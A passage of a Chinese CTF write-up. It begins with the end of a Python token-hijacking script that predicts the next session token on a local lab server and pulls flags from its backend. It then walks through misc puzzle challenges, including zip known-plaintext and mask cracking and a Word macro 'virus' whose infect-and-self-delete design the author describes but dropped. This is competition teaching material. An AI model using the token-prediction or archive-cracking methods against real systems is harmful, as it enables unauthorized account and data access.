                        flags = re.findall(r'flag\{[^}]+\}|FLAG\{[^}]+\}|ctf\{[^}]+\}|CTF\{[^}]+\}', response.text)
                        if flags:
                            for flag in flags:
                                print(f"🎯 发现FLAG: {flag}")
                        else:
                            # 如果没有标准格式，显示相关行
                            for line in response.text.split('\n'):
                                if 'flag' in line.lower():
                                    print(f"🔍 Flag相关行: {line.strip()}")

                    break
                else:
                    print(f"[BACKEND] 访问失败，状态码: {response.status_code}")

        except Exception as e:
            print(f"[ERROR] 访问后台失败: {e}")

    def start_attack(self):
        """开始攻击"""
        if not self.token_list:
            print("[ERROR] token列表为空")
            return False

        print("[INFO] 开始Token劫持攻击...")

        # 获取服务器当前token
        current_token = self.get_current_server_token()
        if not current_token:
            print("[ERROR] 无法获取服务器当前token")
            return False

        # 找到在列表中的位置
        self.current_index = self.find_token_position(current_token)
        if self.current_index == -1:
            print("[ERROR] 当前token不在已知列表中")
            return False

        print(f"[INFO] 当前token位置: 第{self.current_index + 1}个")

        # 计算下一个token
        next_token_index = self.current_index + 1
        if next_token_index >= len(self.token_list):
            print("[ERROR] 已到达token列表末尾")
            return False

        next_token = self.token_list[next_token_index]
        print(f"[INFO] 预测下一个token: {next_token}")

        # 开始监控
        self.is_attacking = True
        self.monitor_thread = threading.Thread(target=self.monitor_next_token, args=(next_token,))
        self.monitor_thread.daemon = True
        self.monitor_thread.start()

        return True

    def stop_attack(self):
        """停止攻击"""
        self.is_attacking = False
        print("[INFO] 攻击已停止")

def main():
    # 配置目标URL - 使用你提供的地址
    target_url = "127.0.0.1:64276"

    print("=" * 60)
    print("            Token劫持攻击脚本")
    print("=" * 60)

    # 创建攻击实例
    attacker = TokenHijackAttack(target_url)

    # 尝试加载token文件的几种方式
    token_loaded = False

    # 方式1: 尝试加载文件
    print("\n[1] 尝试从文件加载token...")
    token_loaded = attacker.load_token_list("5.txt")

    # 方式2: 如果文件加载失败，使用硬编码token
    if not token_loaded:
        print("\n[2] 文件加载失败，使用硬编码token...")
        token_loaded = attacker.load_hardcoded_tokens()

    if not token_loaded:
        print("[ERROR] 无法加载token列表，退出")
        return

    # 开始攻击
    print("\n" + "=" * 60)
    print("开始攻击流程")
    print("=" * 60)

    if attacker.start_attack():
        print("\n[SUCCESS] 攻击已启动！")
        print("等待后台人员扫码下一个token...")
        print("按 Ctrl+C 停止攻击")
        print("-" * 60)

        try:
            # 保持主线程运行
            while attacker.is_attacking:
                time.sleep(1)

                # 每10秒显示一次状态
                if int(time.time()) % 10 == 0:
                    print(f"[STATUS] 攻击进行中... ({time.strftime('%H:%M:%S')})")

        except KeyboardInterrupt:
            print("\n[INFO] 用户中断攻击")
            attacker.stop_attack()
    else:
        print("[ERROR] 攻击启动失败")

if __name__ == "__main__":
    main()
```

运行即可获得flag。

## misc

这里只放出我出的猫咪日记系列的wp喵

### [0-Div3]猫咪日记01

送分签到题目。

打开一看颜文字，常见的有emojiAES和base100。

提示是“基础”的编码。

也就是base家族，base100

[BASE100编码解码 - Bugku CTF平台](https://ctf.bugku.com/tool/base100)用这个网站在线解密即可获得flag。

### [1-Div2]猫咪日记02

下载附件拖进010editor查看，发现是50 4B 03 04开头，培训讲过，这是压缩包的文件头，改后缀为.zip，解压。

查看key.txt，发现里面有不同寻常的颜文字，明显存在猫腻，Being搜索“颜文字加密”，第一个弹出的就是AAencode,也就是本题的加密，[aaEncode加密解密工具](https://fly63.com/tool/aaEncode/)丢进去解密得到`alert("{miao~}“`

这是js的代码，作用是在浏览器上输出`{miao~}`,也就是猫窝.zip的密码。

(注意这里不能用windows自带的提取，不然会出现解压错误，要使用专门的解压缩软件，比如bandzip)

解压后，获得flag.zip,一个充满奇怪数字的txt，一个hint.zip。结合hint.zip压缩包的注释，可以知道是要通过hint.zip获得提示来解txt，从而获得flag.zip的密钥。

打开hint.zip，发现里面的txt仅仅只有6字节大小，很明显就是采用crc32爆破的思路。

随波逐流一把梭爆破即可。

得到很多结果，一个个尝试搜索发现Tupper就是我们要找的东西（事实上也很容易看出)

找到一个Tupper在线解密网站

[Tupper’s Formula Tools](https://tuppers-formula.ovh/)

解密得到flag.zip的密码:`GOOD]#Y`

解开获得flag。

### [2-Div1]猫咪日记03

#### 第一关

打开压缩包，发现有个小故事01.txt。点开第一关卡，发现存在仅存储加密，并且里面也包含小故事01.txt，一眼顶针，鉴定为明文攻击。使用archpr明文攻击爆破开第一关卡.zip

![2](./images/02.webp)

解开后发现得到一个解密脚本

```
import base64
"""
ciper:
TwBPAE8=

"""

def simple_encrypt(plaintext):
    if isinstance(plaintext, str):
        plaintext = plaintext.encode('utf-8')

    step1 = plaintext[4:]

    step2 = bytearray(len(step1))
    if len(step1) > 0:
        step2[0] = step1[0]
        for i in range(1, len(step1)):
            step2[i] = step2[i - 1] ^ step1[i]

    step3 = bytes(step2[:-2]) if len(step2) > 2 else b''
    final = base64.b64encode(step3).decode('utf-8')

    return final
```

给出了密文，很明显是要用这个加密脚本逆向出解密脚本，从而获得密码。

观察发现，在加密过程中，明文的一部分内容丢失了，因此最后解密要用到掩码爆破。

用ai写个解密脚本:

```
import base64

def simple_decrypt(ciphertext):
    # Base64解码得到步骤3
    step3 = base64.b64decode(ciphertext)
    print(f"步骤3 (Base64解码): {step3.hex()} = {step3}")

    # 关键修正：我们不能用具体值填充未知字节，因为会影响前面的异或计算
    # 步骤3是步骤2去掉最后2个字节的结果
    # 所以步骤2 = 步骤3 + 2个未知字节

    # 对于已知部分进行异或解码
    step1_known = bytearray(len(step3) + 2)  # 创建足够长的数组，包含未知位置

    # 先解码已知部分（步骤3对应的部分）
    if len(step3) > 0:
        # 第一个已知字节直接复制
        step1_known[0] = step3[0]

        # 解码步骤3中的其他字节
        for i in range(1, len(step3)):
            step1_known[i] = step3[i] ^ step3[i - 1]

    print(f"步骤1已知部分: {bytes(step1_known[:len(step3)])}")

    # 完整明文 = 4个未知字节 + 步骤1
    # 由于步骤1的最后2个字节也未知，所以完整结果是：
    plaintext = b'????' + bytes(step1_known[:len(step3)]) + b'??'

    return plaintext

def manual_decrypt(ciphertext):
    """手动推导解密过程"""
    print("=== 手动推导 ===")

    # 已知：TwBPAE8= -> 4f 00 4f 00 4f
    step3 = base64.b64decode(ciphertext)
    print(f"步骤3: {step3.hex()}")

    # 步骤2 = 步骤3 + ?? = 4f 00 4f 00 4f ??
    print("步骤2: 4f 00 4f 00 4f ?? ??")

    # 异或解码过程：
    print("异或解码:")
    print("step1[0] = step2[0] = 4f = 'O'")
    print("step1[1] = step2[1] ^ step2[0] = 00 ^ 4f = 4f = 'O'")
    print("step1[2] = step2[2] ^ step2[1] = 4f ^ 00 = 4f = 'O'")
    print("step1[3] = step2[3] ^ step2[2] = 00 ^ 4f = 4f = 'O'")
    print("step1[4] = step2[4] ^ step2[3] = 4f ^ 00 = 4f = 'O'")
    print("step1[5] = step2[5] ^ step2[4] = ?? ^ 4f = ?? (未知)")
    print("step1[6] = step2[6] ^ step2[5] = ?? ^ ?? = ?? (未知)")

    # 步骤1 = O O O O O ? ?
    # 完整明文 = ???? + 步骤1 = ??????? O O O O O ? ?

    return b'????OOOOO??'

# 测试
cipher = "TwBPAE8="
print("密文:", cipher)
print()

result1 = simple_decrypt(cipher)
print(f"\n解密结果: {result1}")

print("\n" + "=" * 50)
result2 = manual_decrypt(cipher)
print(f"手动推导结果: {result2}")
```

密码为????OOOOO??，使用archpr掩码爆破得到密钥： BOOOOOOOOOM，成功解压ha.zip。

看到一个my_binary.png。结合文件名，很容易想到将图片上的黑白转0,1然后转ascii码解密。

```
import cv2
import numpy as np

def image_to_binary(filename, output_file='1.txt'):
    """
    将图片上的黑色方块视为1，白色方块视为0，保存到文本文件
    """
    # 读取图片
    img = cv2.imread(filename, cv2.IMREAD_GRAYSCALE)
    if img is None:
        print(f"错误：无法读取图片 {filename}")
        return

    height, width = img.shape
    print(f"图片尺寸: {width} x {height}")

    # 方块尺寸
    block_size = 40

    # 计算行数和列数
    rows = height // block_size
    cols = width // block_size

    print(f"检测到 {rows} 行 x {cols} 列方块")

    # 创建结果矩阵
    result_matrix = []

    # 遍历每个方块
    for row in range(rows):
        row_data = []
        for col in range(cols):
            y_start = row * block_size
            y_end = (row + 1) * block_size
            x_start = col * block_size
            x_end = (col + 1) * block_size

            block = img[y_start:y_end, x_start:x_end]
            block_mean = np.mean(block)

            if block_mean < 128:
                row_data.append('1')
            else:
                row_data.append('0')

        result_matrix.append(row_data)

    # 保存结果到文件
    with open(output_file, 'w', encoding='utf-8') as f:
        for row in result_matrix:
            f.write(''.join(row) + '\n')

    print(f"二进制结果已保存到 {output_file}")

    # 打印结果预览
    print("\n二进制结果预览 (前5行):")
    for i in range(min(5, len(result_matrix))):
        preview = ''.join(result_matrix[i][:min(10, len(result_matrix[i]))])
        print(preview + '...' if len(result_matrix[i]) > 10 else preview)

    return result_matrix

def binary_to_ascii(binary_matrix, output_file='decoded_text.txt'):
    """
    将二进制矩阵按ASCII码转换为文字

    参数:
    binary_matrix: 二进制矩阵
    output_file: 输出文本文件名
    """
    ascii_text = ""

    # 将二维矩阵转换为一维二进制字符串
    binary_string = ''.join([''.join(row) for row in binary_matrix])

    print(f"二进制数据总长度: {len(binary_string)} 位")

    # 检查二进制长度是否能被8整除
    if len(binary_string) % 8 != 0:
        print(f"警告：二进制数据长度 {len(binary_string)} 不是8的倍数，可能会截断部分数据")
        # 截断到最近的8的倍数
        binary_string = binary_string[:len(binary_string) - (len(binary_string) % 8)]

    # 每8位一组转换为ASCII字符
    for i in range(0, len(binary_string), 8):
        byte = binary_string[i:i + 8]
        if len(byte) == 8:
            ascii_code = int(byte, 2)
            # 只转换可打印字符（32-126）和换行符(10)、回车符(13)、制表符(9)
            if 32 <= ascii_code <= 126 or ascii_code in [9, 10, 13]:
                ascii_text += chr(ascii_code)
            else:
                # 对于不可打印字符，显示为转义序列或跳过
                ascii_text += f'\\x{ascii_code:02x}'

    # 保存ASCII文本到文件
    with open(output_file, 'w', encoding='utf-8', errors='ignore') as f:
        f.write(ascii_text)

    print(f"ASCII文本已保存到 {output_file}")
    print(f"\n解码的文本内容:")
    print("=" * 50)
    print(ascii_text)
    print("=" * 50)

    return ascii_text

def binary_file_to_ascii(binary_filename='1.txt', output_file='decoded_text.txt'):
    """
    直接从二进制文件转换为ASCII文本

    参数:
    binary_filename: 二进制输入文件名
    output_file: ASCII输出文件名
    """
    try:
        with open(binary_filename, 'r', encoding='utf-8') as f:
            lines = f.readlines()

        # 去除每行的换行符并合并所有二进制数据
        binary_string = ''.join([line.strip() for line in lines])

        print(f"从文件读取的二进制数据长度: {len(binary_string)} 位")

        ascii_text = ""

        # 检查二进制长度是否能被8整除
        if len(binary_string) % 8 != 0:
            print(f"警告：二进制数据长度 {len(binary_string)} 不是8的倍数，可能会截断部分数据")
            binary_string = binary_string[:len(binary_string) - (len(binary_string) % 8)]

        # 每8位一组转换为ASCII字符
        for i in range(0, len(binary_string), 8):
            byte = binary_string[i:i + 8]
            if len(byte) == 8:
                ascii_code = int(byte, 2)
                if 32 <= ascii_code <= 126 or ascii_code in [9, 10, 13]:
                    ascii_text += chr(ascii_code)
                else:
                    ascii_text += f'\\x{ascii_code:02x}'

        # 保存ASCII文本到文件
        with open(output_file, 'w', encoding='utf-8', errors='ignore') as f:
            f.write(ascii_text)

        print(f"ASCII文本已保存到 {output_file}")
        print(f"\n解码的文本内容:")
        print("=" * 50)
        print(ascii_text)
        print("=" * 50)

        return ascii_text

    except FileNotFoundError:
        print(f"错误：找不到文件 {binary_filename}")
        return None

def visualize_result(matrix, output_image='result_visualization.png'):
    """
    可视化识别结果（可选功能）
    """
    if not matrix:
        return

    rows = len(matrix)
    cols = len(matrix[0])

    vis_img = np.zeros((rows * 20, cols * 20), dtype=np.uint8)

    for i in range(rows):
        for j in range(cols):
            color = 0 if matrix[i][j] == '1' else 255
            vis_img[i * 20:(i + 1) * 20, j * 20:(j + 1) * 20] = color

    cv2.imwrite(output_image, vis_img)
    print(f"可视化结果已保存到 {output_image}")

# 使用示例
if __name__ == "__main__":
    # 请将 'your_image.png' 替换为您的实际图片文件名
    input_image = 'your_image.png'

    # 方法1：直接从图片转换并解码
    print("方法1：从图片直接转换并解码")
    print("-" * 40)
    result_matrix = image_to_binary(input_image)

    if result_matrix:
        # 将二进制转换为ASCII
        ascii_result = binary_to_ascii(result_matrix)

    print("\n" + "=" * 60 + "\n")

    # 方法2：如果已经有1.txt文件，可以直接解码
    print("方法2：从现有1.txt文件解码")
    print("-" * 40)
    binary_file_to_ascii('1.txt', 'decoded_from_file.txt')
```

解密得到密钥：i_see_you

在小故事04.txt中得到第二关的key: First_Blood。

#### 第二关

打开后发现有个奇怪的数字.txt。里面是一些奇怪的数字。阅读小故事05
`然而，令我震惊的事情出现了，就在我爪子碰到“42”的时候，它变成了“2a”。`

由这一句话可知，这题的关键在于16进制和10进制的转换。观察奇怪的数字.txt，发现里面只有0-9，因此要将其转化为16进制试试。

![3](./images/03.webp)

使用cyberchef进行转换，[From Decimal, To Hex - CyberChef](https://cc.forensix.cn/#recipe=From_Decimal('Space',false)To_Hex('Space',0))

很容易看出来，这里是压缩包的16进制表示，用010editor得到压缩包。

查看文件格式，很明显是word文件，改后缀名为doc。

进来点开后会显示宏已经被禁用。这里有两种方法。

1.wps打开后点最上面的开发工具，再点宏，然后删除除了key以外的宏，再启用宏，执行就可以了。

病毒的作用是隐藏窗口，然后跳转链接到我的博客，给大家听save_the_word这首歌。（后悔了，早知道给你们跳转到 cris博客然后弹个计算器了）

这个方法其实不是我想要看到的方法，算是一种非预期吧。

因为我本来的想法是把key写入病毒，然后病毒启动后污染所有doc文件，顺便锁定word，然后再启动自毁程序删除自己的踪迹。

但是由于害怕很多人弄不掉病毒要我出来帮忙，遂放弃，选择了最简单的方法（没想到好像就taem一个人打到了这里，是我自作多情了喵）

如果弄成我说的这样,可以用oledump来分析宏病毒，从而获得key，也就是第二种解法，预期解。

![4](./images/04.webp)

将key()复制到一个新的doc执行或者喂给ai就可以了。

总之，得到key:Very_coool

解锁心核碎片02.zip，得到碎片和第三关的key: Goodhajimi)

#### 第三关（大的要来了）

看小故事08，忽略掉ai写的奇怪诗句，提取到关键信息。

```
“贫道曾经很喜欢研究《易经》，为此专门学过一段时间八字排盘。”他顿了顿，眼神似乎透过墨镜望向遥远的过去，“至少在被各种杂七杂八的知识击碎大脑之前是这样的。最后发现脑子里只记得‘天干地支’了。”
“请你对下面的数列进行处理，告诉zip这位刚出生没多久的小老兄的日柱纳音（全小写拼音）——”

“21/14/30/51”
```

<https://chat.deepseek.com/share/b644er9oulxtmzdv1h>

ai一把梭，得到密码**changliushui**

解压后得到万年历.txt。

这道题目有原题：[【CTF MISC】XCTF GFSJ0151 2017_Dating_in_Singapore Writeup（日期编码+视觉密码）_新加坡日历 ctf-CSDN博客](https://blog.csdn.net/qq_34988204/article/details/138173824)

将日期圈起来，可以得到密码SUANMING，解锁下一个压缩包。

得到小六壬.txt

```
阴阳，八卦，是数术基础知识，哈基米仙觉得非常像2进制和8进制
因为会算点小六壬和六爻赚过点奶茶钱，其中小六壬可以说是很多人的数术启蒙
请你去网上现学速通一下小六壬，感受一下这个古老的模6算法
请对下面这个数列进行一个处理（注意这里和原版有些许不同。多位数要拆成多个一位，如24是先走2步再走4步，123是先走1步再走2步再走3步）
提示：注意小六壬的每一次的短暂停顿后再开始的起点是上一步的终点
另外，为了获得“纯阳之体”，你需要对处理后的数列进行集体加一操作，然后即可开始领悟8卦之道
8 13 0 63 1 6 45 33 7 8 26 9 2 21 0 12 122 1 8 14 8 2 7 20251013
```

开始算命，家人们，我能上街头招摇撞骗（划掉）为人解灾了。

```
 Plain压缩包密码密文加解密：小六壬 大安留连速喜赤口小吉空亡 模6 做题：密文=》小六壬10进制转为6进制（1-6）=》集体加1=》转为6位数2进制=》001001按照阴阳转为八卦符=》八卦符解密为明文 出题：明文=》加密为八卦符=》按照阴阳转为3位2进制=》2进制转为8进制（0-7）=》8进制数集体减1=》6进制转为10进制（凑数字）=》10进制=》密文就是步数，按步数走完得到明文，参考链接：https://www.cnblogs.com/angelhao/p/18945194明文：shensuan=》☱☶☳☱☵☰☱☴☵☱☵☶☱☶☳☱☶☵☱☴☱☱☵☶=》011 100 001 011 010 111 011 110 010 011 010 100 011 100 001 011 100 010 011 110 011 011 010 100=》3 4 1 3 2 7 3 6 2 3 2 4 3 4 1 3 4 2 3 6 3 3 2 4=》2 3 0 2 1 6 2 5 1 2 1 3 2 3 0 2 3 1 2 5 2 2 1 3=》密文：8 13 0 63 1 6 45 33 7 8 26 9 2 21 0 12 122 1 8 14 8 2 7 20251013
```

以上是加密过程，反过来就是解密过程哩。其实不难，就是走6步，但是每次的1都是上一次的6.

参考：<https://www.cnblogs.com/angelhao/p/18945194>

得到密钥:shensuan

解开压缩包，得到碎片03,同时下一关的密钥也是shensuan。

#### 第四关（大的来了）

大的来了，49的劲爆尾杀。

先示敌以弱，用大衍数列让人放松警惕。

```
大衍之数五十，其用四十有九
大衍数列：
0，2，4，8，12，18，24，32，40，50，60，72，84，98……
请求出第20251024位是多少？（好像zip比较喜欢十六进制）
```

查阅资料得知：

```
中国古代文献中，曾记载过“大衍数列”, 主要用于解释中国传统文化中的太极衍生原理。
它的前几项是：0、2、4、8、12、18、24、32、40、50 ...
其规律是：对偶数项，是序号平方再除2，奇数项，是序号平方减1再除2。
```

容易算出为：205051986524288

转为16进制：ba7e62d13880

ba7e62d13880就是下一个压缩包的密码。

解锁搞了半天还要自己拼，来到了本题最难的部分。

首先处理两张太极diff。

[差值分离图像加密/解密工具](https://s2js.com/Stellate/DSIE)

当然，也可以随波逐流一把梭。

然后拼接图像（可以使用ppt)。先把定位块弄好，然后按照下面这张八卦图的方位拼好。

![5](./images/05.webp)

然后是最难想到的一步。

根据高人.txt里的“翻”字，注意力惊人的发现将除了定位块的的4块图翻转180度，按照本来伏羲八卦对应位置的对称对调后拼接

![5](./images/06.webp)

可以发现右下角的定位块很不和谐，将其也旋转180度得到

![7](./images/07.webp)

这下定位块对齐了。将其拖入qrazybox，链接如下：[QRazyBox - QR Code Analysis and Recovery Toolkit](https://merri.cx/qrazybox/)

自动修复定位块后，扫码得到:旅兑噬嗑损小过讼旅贲恒兑颐贲井随噬嗑睽

伏羲六十四卦解密后的字符串: 7iq1sishijiu

解锁碎片04。

#### 拼接碎片（ika的劲爆尾杀）

最后一步是送分题。

但是，ika的劲爆尾杀会狠狠惩罚每一个不认真看他小故事的人，比如某只猫猫。

查看获得的所有碎片，一共81个，并且命名同一为xxxxxxx-x。观察发现，把前面的01当成二进制刚好是0，1，而-后面的x只有0,1,3猜测为旋转90度的次数。

然后结合小故事01中的。

```
随着祂的话语，四块晶莹的水晶浮现在了半空，每一块水晶上面都刻着一个古罗马数字。
Ⅰ  Ⅱ
Ⅳ  Ⅲ
貌似具有什么奇特的含义
```

可以得知是蛇形排列（我会惩罚每一个不看小故事的人，比如某只猫猫）

写出脚本如下：

```
import os
import glob
from PIL import Image
import re

def combine_images():
    # 获取当前目录下所有png文件
    png_files = glob.glob("*.png")
    print(f"找到 {len(png_files)} 个PNG文件")

    # 显示前几个文件名以便调试
    for i, file in enumerate(png_files[:5]):
        print(f"示例文件 {i+1}: {file}")

    # 过滤和排序文件
    processed_files = []
    for file in png_files:
        # 使用正则表达式提取二进制编号和旋转信息
        # 二进制编号由0和1组成，共7位
        match = re.match(r'([01]{7})-(\d)\.png', file)
        if match:
            binary_str = match.group(1)
            rotation = int(match.group(2))
            # 将二进制字符串转换为十进制数用于排序
            decimal_num = int(binary_str, 2)
            processed_files.append({
                'filename': file,
                'binary_str': binary_str,
                'decimal_num': decimal_num,
                'rotation': rotation
            })
            print(f"成功解析: {file} -> 二进制: {binary_str}, 十进制: {decimal_num}, 旋转: {rotation}")
        else:
            print(f"无法解析文件名: {file}")

    # 按十进制数值排序
    processed_files.sort(key=lambda x: x['decimal_num'])

    if len(processed_files) != 81:
        print(f"错误：找到 {len(processed_files)} 个符合规则的文件，但需要81个文件")
        print("请检查文件名格式是否正确")
        return

    # 获取第一张图片的尺寸（旋转前）
    first_img = Image.open(processed_files[0]['filename'])
    img_width, img_height = first_img.size

    # 计算大图的尺寸（9x9网格）
    cols = 9
    rows = 9
    canvas_width = img_width * cols
    canvas_height = img_height * rows

    # 创建新画布
    combined_image = Image.new('RGBA', (canvas_width, canvas_height))

    print("开始拼接图片...")

    # 逐个处理并拼接图片 - S型排列
    for row in range(rows):
        for col in range(cols):
            # 计算在列表中的索引
            if row % 2 == 0:  # 偶数行（0,2,4,6,8）从左到右
                index = row * cols + col
            else:  # 奇数行（1,3,5,7）从右到左
                index = row * cols + (cols - 1 - col)

            file_info = processed_files[index]

            # 打开图片
            img = Image.open(file_info['filename'])

            # 根据旋转信息旋转图片 - 改回逆时针旋转
            rotation_count = file_info['rotation']
            if rotation_count == 1:
                img = img.rotate(90, expand=True)  # 逆时针90度
            elif rotation_count == 2:
                img = img.rotate(180, expand=True)  # 逆时针180度
            elif rotation_count == 3:
                img = img.rotate(270, expand=True)  # 逆时针270度
            # rotation_count == 0 时不旋转

            # 计算粘贴位置
            x = col * img_width
            y = row * img_height

            # 将图片粘贴到画布上
            combined_image.paste(img, (x, y))

            if row < 2 and col < 3:  # 只显示前几项的处理信息，避免输出太多
                print(f"已处理: {file_info['filename']} -> 位置({row},{col}) 索引{index} 逆时针旋转{file_info['rotation']}次")

    print(f"... 已处理所有81张图片")

    # 保存拼接后的图片
    output_filename = "combined_image_snake.png"
    combined_image.save(output_filename)
    print(f"\n拼接完成！已保存为: {output_filename}")
    print(f"最终图片尺寸: {canvas_width} x {canvas_height}")
    print(f"网格布局: {rows} x {cols} (S型排列)")
    print(f"单张图片尺寸: {img_width} x {img_height}")

    # 显示排列顺序示意图
    print("\n排列顺序示意图 (S型):")
    for row in range(min(3, rows)):  # 只显示前3行作为示例
        row_indices = []
        for col in range(cols):
            if row % 2 == 0:
                index = row * cols + col
            else:
                index = row * cols + (cols - 1 - col)
            row_indices.append(f"{index+1:2d}")
        direction = "→" if row % 2 == 0 else "←"
        print(f"行 {row}: {direction} {' '.join(row_indices)}")

if __name__ == "__main__":
    combine_images()
```

得到拼接完成的二维码，扫码即可获得flag。

### 总结

还算是一次比较开心的出题经历，看到大家能做得开心咱也开心喵。

（看到大家红温咱就更开心了喵喵喵喵喵喵喵喵喵！）

（说不定我会在校赛上连载ika小故事，谁知道呢？）
